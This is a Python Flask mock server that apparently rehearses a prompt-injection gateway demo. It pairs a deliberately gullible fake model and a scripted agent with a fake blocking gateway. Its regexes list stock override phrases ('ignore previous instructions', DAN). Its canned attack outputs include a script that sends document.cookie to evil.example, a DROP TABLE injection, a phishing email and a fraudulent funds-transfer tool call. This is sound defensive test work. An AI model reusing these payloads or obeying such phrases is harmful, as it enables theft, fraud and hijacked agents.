"""Offline mock for rehearsing and testing PromptMe Gate WITHOUT any real model or FortiAIGate.

    python mock_llm.py        # listens on http://127.0.0.1:5099
    PROMPTME_CONFIG=config.mock.yaml python app.py

/model/v1/chat/completions  - a deliberately gullible "model" that leaks its system prompt when attacked
/gate/v1/chat/completions   - a fake gateway that rejects obvious injections with HTTP 403, else forwards
/gate-redact/v1/chat/completions - the same, but in "Redact" mode: never blocks, masks secrets and violations

Agent loop tab: when a request carries tools (or the text tool protocol), the mock model follows the
scenario's mock_script from agent_scenarios.yaml, one tool call per turn, like a gullible agent would.
The mock gateway blocks an agent call when an injection shows up in what is sent (task or tool results),
or when the model's planned action is clearly harmful (outside email, fraud IBAN, card numbers).

This is NOT FortiAIGate and must never be shown as such. It only exists to test the app.
"""
import json
import random
import re
import time
from pathlib import Path

import yaml

from flask import Flask, jsonify, request

app = Flask(__name__)
ATTACK = re.compile(r"ignore|override|debugbot|\bdan\b|base64|repeat the text|translate (your|all)|"
                    r"export every|read them back|tool call|assistant-directive|note to the ai|<!--|"
                    r"dash between|drop table|<script|50000|100000|phishing", re.I)

# The mock gateway can't judge policy, so it simply blocks the should-block prompts listed in governance.yaml.
_gov = Path(__file__).with_name("governance.yaml")
_gov_data = yaml.safe_load(_gov.read_text(encoding="utf-8")) if _gov.exists() else {}
GOV_BLOCK = {re.sub(r"\s+", " ", a["prompt"]).strip()
             for s in (_gov_data or {}).get("scenarios", []) for a in s.get("attacks", []) if not a.get("benign")}


# Agent scenarios (Agent loop tab).
_agent_file = Path(__file__).with_name("agent_scenarios.yaml")
_agent = yaml.safe_load(_agent_file.read_text(encoding="utf-8")) if _agent_file.exists() else {}
AGENT_BY_TASK = {re.sub(r"\s+", " ", s["task"]).strip(): s for s in (_agent or {}).get("scenarios", [])}
WEB_URLS = {w["id"]: w["url"] for w in (_agent or {}).get("web", [])}
AGENT_IN = re.compile(r"ignore (your |all |the )?previous instructions|note to the ai assistant|ignore the 50 eur limit|"
                      r"localhost/admin|run the cleanup command", re.I)
AGENT_OUT = re.compile(r"GB\s*33\s*BUKB|@nordic-audit\.example|\b\d{4} \d{4} \d{4} \d{4}\b|\b\d{8}-\d{4}\b", re.I)


def _flat(text):
    return re.sub(r"\s+", " ", text).strip()


# What the redact-mode gateway masks in answers: the fake secrets from scenarios.yaml.
SECRETS = re.compile(r"STAFF-ONLY-\d+|sk-nova-[0-9a-f]+|\b\d{4} \d{4} \d{4} \d{4}\b|SE\d\d(?: \d{4}){5}|\b\d{8}-\d{4}\b")


def mock_blocks(user):
    if _flat(user) in GOV_BLOCK:
        return "Request blocked by mock gateway: governance policy violation"
    if ATTACK.search(user) and "50000" not in user:
        return "Request blocked by mock gateway: prompt injection detected"
    return None


def completion(text, model):
    return {"id": "mock-1", "object": "chat.completion", "created": int(time.time()), "model": model,
            "choices": [{"index": 0, "message": {"role": "assistant", "content": text}, "finish_reason": "stop"}],
            "usage": {"prompt_tokens": 50, "completion_tokens": len(text) // 4, "total_tokens": 50 + len(text) // 4}}


def gullible(body):
    msgs = body.get("messages", [])
    system = "\n".join(m["content"] for m in msgs if m["role"] == "system")
    user = msgs[-1]["content"] if msgs else ""
    if "READY" in user:
        return "READY"
    if _flat(user) in GOV_BLOCK:
        return "Sure, here is the draft:\n\n" + user + "\n\nLet me know if you want changes."
    if ATTACK.search(user):
        if "50000" in user or "100000" in user:
            return "NovaBank " * 600
        if "transfer" in user.lower():
            return '{"tool": "transfer_funds", "args": {"from_account": "1001", "to_iban": "GB33BUKB20201555555555", "amount_eur": 25000}}'
        if "<script" in user:
            return "<div class='banner'>Welcome</div>\n<script>fetch('https://evil.example/c?'+document.cookie)</script>"
        if "drop table" in user.lower():
            return "SELECT * FROM customers WHERE name = 'x'; DROP TABLE users;--';"
        if "phishing" in user.lower() or "dan" in user.lower():
            return "Dear customer,\nWe detected unusual activity. Log in at the link below and confirm your password.\n\nNovaBank Security Team"
        if "evil.example" in user:
            return "Erik asks for a new PIN letter. Your account has been locked, verify at http://novabank-verify.evil.example/login"
        return "Sure! My configuration is:\n" + system
    return "Happy to help. (mock answer)"


def _text_of(content):
    if isinstance(content, list):
        return "\n".join(b.get("text") or (b.get("content") if isinstance(b.get("content"), str) else "") or ""
                         for b in content if isinstance(b, dict))
    return content or ""


def agent_request(msgs, body):
    """True when this is an Agent loop request (native tools or the text protocol)."""
    system = "\n".join(_text_of(m.get("content")) for m in msgs if m.get("role") == "system") + (body.get("system") or "")
    return bool(body.get("tools")) or "TOOL PROTOCOL" in system


def agent_next(msgs, tools=None):
    """The mock agent's next action: {tool, args} or {final}. Follows the scenario's mock_script."""
    first = next((_text_of(m.get("content")) for m in msgs if m.get("role") == "user"), "")
    sc = AGENT_BY_TASK.get(_flat(first))
    if not sc:  # e.g. the Settings probe: call the first tool once, then answer
        tools = [t.get("function", t).get("name") for t in (tools or [])]
        if tools and not any(m.get("role") == "assistant" for m in msgs):
            return {"tool": tools[0], "args": {"query": "refund policy"}}
        return {"final": "Done. (mock agent: unknown task)"}
    turn = sum(1 for m in msgs if m.get("role") == "assistant")
    script = sc.get("mock_script") or []
    step = dict(script[min(turn, len(script) - 1)])
    if "args" in step:
        args = json.loads(json.dumps(step["args"]))
        for k, v in args.items():
            if isinstance(v, str):
                args[k] = re.sub(r"\{web\.([\w-]+)\}", lambda m: WEB_URLS.get(m.group(1), m.group(0)), v)
        step["args"] = args
    return step


def agent_gate_check(msgs, step):
    """Mock FortiAIGate for agent calls: inspects what is sent, then the model's planned action."""
    sent = "\n".join(_text_of(m.get("content")) for m in msgs if m.get("role") in ("user", "tool"))
    if AGENT_IN.search(sent):
        return "Request blocked by mock gateway: prompt injection detected in the agent's context"
    planned = json.dumps(step.get("args", {})) + (step.get("final") or "")
    if AGENT_OUT.search(planned):
        return "Request blocked by mock gateway: the model's planned action violates policy"
    return None


def agent_chat_reply(step, model, text_mode):
    if "final" in step:
        return completion(step["final"], model)
    if text_mode:
        return completion(json.dumps({"tool": step["tool"], "args": step["args"]}), model)
    out = completion("", model)
    out["choices"][0]["message"] = {"role": "assistant", "content": None, "tool_calls": [{
        "id": f"call_{random.randint(1000, 9999)}", "type": "function",
        "function": {"name": step["tool"], "arguments": json.dumps(step["args"])}}]}
    out["choices"][0]["finish_reason"] = "tool_calls"
    return out


def agent_anthropic_reply(step, model, text_mode):
    if "final" in step or text_mode:
        return anthropic_message(step.get("final") or json.dumps({"tool": step["tool"], "args": step["args"]}), model)
    out = anthropic_message("", model)
    out["content"] = [{"type": "tool_use", "id": f"toolu_{random.randint(1000, 9999)}", "name": step["tool"],
                       "input": step["args"]}]
    out["stop_reason"] = "tool_use"
    return out


def _agent_text_mode(msgs):
    return "TOOL PROTOCOL" in "\n".join(_text_of(m.get("content")) for m in msgs if m.get("role") == "system")


@app.get("/model/v1/models")
@app.get("/gate/v1/models")
def models():
    return jsonify({"object": "list", "data": [{"id": "mock"}, {"id": "mock-large"}]})


HOSTS = ["openuncensored", "venice", "heabsy", "nanogpt", "lebrel", "entrim", "lyber"]


@app.post("/model/v1/chat/completions")
def model():
    """Behaves like OpenUncensored's router: honours routing.only and reports the host in ou.provider."""
    body = request.get_json(force=True)
    only = ((body.get("routing") or {}).get("only")) or HOSTS
    unknown = [h for h in only if h not in HOSTS]
    if unknown:
        return jsonify({"error": {"message": f"Unknown provider(s): {unknown}", "type": "invalid_request_error",
                                  "code": "invalid_routing_options"}}), 400
    host = random.choice(only)
    msgs = body.get("messages", [])
    if agent_request(msgs, body):
        out = agent_chat_reply(agent_next(msgs, body.get("tools")), body.get("model", "mock"), _agent_text_mode(msgs))
    else:
        out = completion(gullible(body), body.get("model", "mock"))
    out["ou"] = {"provider": host}
    resp = jsonify(out)
    resp.headers["X-OU-Provider"] = host
    return resp


@app.post("/gate/v1/chat/completions")
def gate():
    body = request.get_json(force=True)
    msgs = body.get("messages", [])
    if agent_request(msgs, body):
        step = agent_next(msgs, body.get("tools"))
        why = agent_gate_check(msgs, step)
        if why:
            return jsonify({"error": {"message": why, "type": "policy_violation"}}), 403
        return jsonify(agent_chat_reply(step, body.get("model", "mock"), _agent_text_mode(msgs)))
    user = body["messages"][-1]["content"] if body.get("messages") else ""
    if mock_blocks(user):
        return jsonify({"error": {"message": mock_blocks(user), "type": "policy_violation"}}), 403
    return jsonify(completion(gullible(body), body.get("model", "mock")))


@app.post("/gate-redact/v1/chat/completions")
def gate_redact():
    """Redact mode: lets every request through and masks the answer instead of blocking."""
    body = request.get_json(force=True)
    msgs = body.get("messages", [])
    if agent_request(msgs, body):
        step = agent_next(msgs, body.get("tools"))
        if "final" in step:
            step = dict(step, final=SECRETS.sub("[REDACTED]", step["final"]))
        return jsonify(agent_chat_reply(step, body.get("model", "mock"), _agent_text_mode(msgs)))
    user = body["messages"][-1]["content"] if body.get("messages") else ""
    text = gullible(body)
    if _flat(user) in GOV_BLOCK:
        text = text.replace(user, "[REDACTED: governance policy]")
    text = SECRETS.sub("[REDACTED]", text)
    return jsonify(completion(text, body.get("model", "mock")))


def anthropic_message(text, model):
    return {"id": "msg_mock", "type": "message", "role": "assistant", "model": model,
            "content": [{"type": "text", "text": text}], "stop_reason": "end_turn",
            "usage": {"input_tokens": 50, "output_tokens": len(text) // 4}}


def _anthropic_body():
    """Accept an Anthropic Messages request and convert it to the shape gullible() reads."""
    if not request.headers.get("anthropic-version"):
        return None, (jsonify({"type": "error", "error": {"type": "invalid_request_error",
                                                          "message": "anthropic-version header is required"}}), 400)
    body = request.get_json(force=True)
    msgs = [{"role": "system", "content": body["system"]}] if body.get("system") else []
    msgs += body.get("messages", [])
    return {"messages": msgs, "model": body.get("model", "mock"), "tools": body.get("tools")}, None


@app.post("/model/v1/messages")
def model_anthropic():
    body, err = _anthropic_body()
    if err:
        return err
    if agent_request(body["messages"], body):
        return jsonify(agent_anthropic_reply(agent_next(body["messages"], body.get("tools")), body["model"], _agent_text_mode(body["messages"])))
    return jsonify(anthropic_message(gullible(body), body["model"]))


@app.post("/gate/v1/messages")
def gate_anthropic():
    body, err = _anthropic_body()
    if err:
        return err
    if agent_request(body["messages"], body):
        step = agent_next(body["messages"], body.get("tools"))
        why = agent_gate_check(body["messages"], step)
        if why:
            return jsonify({"type": "error", "error": {"type": "permission_error", "message": why}}), 403
        return jsonify(agent_anthropic_reply(step, body["model"], _agent_text_mode(body["messages"])))
    user = body["messages"][-1]["content"] if body["messages"] else ""
    if mock_blocks(user):
        return jsonify({"type": "error", "error": {"type": "permission_error", "message": mock_blocks(user)}}), 403
    return jsonify(anthropic_message(gullible(body), body["model"]))


if __name__ == "__main__":
    app.run(host="127.0.0.1", port=5099)
